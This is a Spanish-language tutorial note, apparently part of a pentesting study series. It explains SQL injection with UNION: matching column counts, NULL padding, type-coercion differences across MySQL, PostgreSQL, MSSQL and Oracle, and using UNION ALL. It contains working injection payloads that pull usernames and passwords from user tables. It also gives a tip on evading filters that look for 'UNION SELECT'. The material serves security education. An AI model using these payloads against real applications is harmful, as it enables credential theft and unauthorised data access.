---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "Qué hace UNION, sus dos requisitos —mismo número de columnas y tipos compatibles— y por qué NULL es el relleno universal"
Fecha de actualización: 2026-12-10
Nota previa: "[[03 - Uso de comentarios]]"
Nota siguiente: "[[05 - Inyección UNION]]"
Area: "[[SQL Injection.base|SQL Injection]]"
---
Hasta ahora hemos manipulado la consulta existente. El siguiente nivel es **inyectar una consulta `SELECT` completa** que se <mark style="background: #FFB8EBA6;">ejecute junto a la original y vuelque datos de cualquier tabla de la base de datos</mark>. La pieza que lo permite es la cláusula `UNION`, base de la inyección `Union-Based`.

# Qué hace `UNION`

<mark style="background: #ADCCFFA6;">`UNION` combina los resultados de varias sentencias `SELECT` en una sola salida</mark>. Con dos tablas, `ports` y `ships`:

```sql
SELECT * FROM ports UNION SELECT * FROM ships;
```

```shell-session
+----------+-----------+
| code     | city      |
+----------+-----------+
| CN SHA   | Shanghai  |
| SG SIN   | Singapore |
| Morrison | New York  |   <- fila procedente de 'ships'
| ZZ-21    | Shenzhen  |
+----------+-----------+
```

La salida fusiona las filas de ambas tablas. Aplicado a una inyección, esto significa que podemos "colgar" un `SELECT` propio del original y <mark style="background: #FFB86CA6;">leer datos de tablas que la consulta legítima nunca tocaría</mark> —credenciales, tokens, lo que sea—.

Fíjate en un detalle del resultado anterior: las cabeceras son `code` y `city`, las de `ports`. <mark style="background: #ADCCFFA6;">Los nombres de columna del resultado los pone siempre el **primer** `SELECT`</mark>; los demás solo aportan filas. Esto importa cuando la aplicación renderiza la tabla por nombre de columna en lugar de por posición: tu fila se imprimirá bajo las cabeceras de la consulta original.

# Requisito 1: mismo número de columnas

`UNION` solo opera entre `SELECT` <mark style="background: #FF5582A6;">con idéntico número de columnas</mark>. Si no coinciden, el motor lanza un error inequívoco:

```shell-session
mysql> SELECT city FROM ports UNION SELECT * FROM ships;
ERROR 1222 (21000): The used SELECT statements have a different number of columns
```

Ese error es, de hecho, la <mark style="background: #ADCCFFA6;">herramienta que usaremos para descubrir cuántas columnas devuelve la consulta original</mark> (siguiente nota). Una vez igualado el número, podemos extraer datos de otras tablas. Si la consulta original es:

```sql
SELECT * FROM products WHERE product_id = '1'
```

y `products` tiene dos columnas, inyectamos:

```sql
SELECT * FROM products WHERE product_id = '1' UNION SELECT username, password FROM passwords-- -
```

y obtenemos `username` y `password` de la tabla `passwords`.

# Requisito 2: columnas de relleno cuando no cuadran

Rara vez la tabla que queremos leer tiene tantas columnas como la original. <mark style="background: #ADCCFFA6;">Se rellenan las posiciones sobrantes con datos "basura" para igualar el conteo</mark>. Sirven números o cadenas; el valor de relleno se devuelve tal cual en su columna. Si `products` tiene dos columnas pero solo queremos `username`:

```sql
UNION SELECT username, 2 FROM passwords
```

Con cuatro columnas en la original:

```sql
UNION SELECT username, 2, 3, 4 FROM passwords-- -
```

```shell-session
+-----------+-----------+-----------+-----------+
| product_1 | product_2 | product_3 | product_4 |
+-----------+-----------+-----------+-----------+
|   admin   |    2      |    3      |    4      |
+-----------+-----------+-----------+-----------+
```

El dato útil (`admin`) aparece en la primera posición; los números rellenan el resto.

> [!important]+
> Usar **números** como relleno tiene una ventaja táctica: sirven de **marcadores de posición**. <mark style="background: #FFB86CA6;">Al ver qué número aparece reflejado en la página sabremos exactamente en qué columna podemos escribir nuestra salida</mark> —técnica central de la [[05 - Inyección UNION|inyección UNION]]—.

# Requisito 3 (el que de verdad te bloquea): tipos compatibles

Los tipos de las columnas unidas deben ser **coercibles entre sí**, y aquí los motores se comportan de forma radicalmente distinta:

| Motor | Comportamiento | Error típico al fallar |
| - | - | - |
| MySQL / MariaDB | Muy laxo: convierte casi todo a texto | (raramente falla) |
| SQLite | Laxo: tipado dinámico por valor | (raramente falla) |
| PostgreSQL | **Estricto** | `UNION types integer and text cannot be matched` |
| MSSQL | **Estricto** | `Conversion failed when converting the varchar value 'x' to data type int` |
| Oracle | Estricto, y exige origen de filas | `ORA-01790: expression must have same datatype as corresponding expression` |

<mark style="background: #ADCCFFA6;">La solución universal es rellenar con `NULL`</mark>: `NULL` encaja en cualquier tipo, así que `UNION SELECT NULL,NULL,NULL` evita errores de tipado mientras se determina la estructura. Se cambian los `NULL` por datos reales solo en las posiciones visibles y de tipo compatible.

<mark style="background: #8000E1A6;">Y hay un regalo en esos errores estrictos: son un oráculo de tipos</mark>. En PostgreSQL o MSSQL, probar `UNION SELECT NULL,'a',NULL` columna por columna te dice exactamente cuál acepta texto, sin necesidad de ver ninguna salida. Es información que en MySQL no obtienes porque nunca se queja.

Cuando una posición visible es numérica y necesitas meter texto ahí, se castea el dato, no se cambia de columna:

```sql
-- PostgreSQL
UNION SELECT NULL, (SELECT string_agg(usename,',') FROM pg_user)::text, NULL
-- MSSQL
UNION SELECT NULL, CAST((SELECT name FROM sys.databases FOR XML PATH('')) AS NVARCHAR(MAX)), NULL
-- Oracle: necesita un origen de filas
UNION SELECT NULL, banner, NULL FROM v$version
```

# `UNION` frente a `UNION ALL`

`UNION` ejecuta una **deduplicación** del resultado combinado; `UNION ALL` no. La diferencia parece cosmética y tiene dos consecuencias prácticas:

- <mark style="background: #FF5582A6;">`UNION` puede **ocultarte filas**</mark>. Si un valor que extraes coincide exactamente con una fila que ya devolvía la consulta original, la deduplicación lo elimina y concluyes que no está. Con `UNION ALL` no pasa.
- Deduplicar exige ordenar o hashear todo el resultado, así que `UNION ALL` es más rápido y **mucho** menos pesado en tablas grandes. En un volcado de miles de filas la diferencia es real.

Añadido: `UNION ALL` <mark style="background: #FFB8EBA6;">puede sortear algún filtro que solo busca la cadena `UNION SELECT`</mark>.

# Dónde aparecen tus filas

Un `UNION` **no garantiza orden alguno** en la salida: tus filas pueden salir antes, después o intercaladas con las legítimas, según el plan que elija el optimizador. En una tabla HTML de 50 productos, encontrar la tuya es un ejercicio de paciencia.

La solución es hacer que la consulta original **no devuelva nada**, dejando tus filas solas en el resultado:

```sql
' AND 1=2 UNION SELECT NULL,username,password,NULL FROM users-- -
cn123456' UNION SELECT NULL,username,password,NULL FROM users-- -
```

<mark style="background: #FFB86CA6;">Cualquiera de las dos formas vacía la mitad legítima</mark>: la primera con una condición falsa, la segunda con un valor de búsqueda que no existe. Es el truco que convierte una extracción ilegible en una tabla limpia, y el que se usa por defecto en un *engagement* real.

> [!info]+
> En un `UNION`, el `ORDER BY` final afecta al **resultado combinado**, no a cada `SELECT`, y solo puede referirse a las columnas de salida por **posición** o por el alias del primer `SELECT` — no por `tabla.columna`. Útil para ordenar un volcado: `... UNION SELECT a,b FROM t ORDER BY 2`.

Con la mecánica de `UNION` clara, la inyección práctica consiste en averiguar el número de columnas, localizar cuáles son visibles en la respuesta y dirigir ahí la extracción: [[05 - Inyección UNION]].

> [!info]+ Fuentes
> - [MySQL 8.4 — UNION Clause](https://dev.mysql.com/doc/refman/8.4/en/union.html) (nombres de columna del primer `SELECT`, `UNION` vs `UNION ALL`)
> - [PostgreSQL — Combining Queries](https://www.postgresql.org/docs/current/queries-union.html) (exigencia de tipos compatibles)
> - [PortSwigger — SQL injection UNION attacks](https://portswigger.net/web-security/sql-injection/union-attacks) (método de sondeo de tipos por columna)
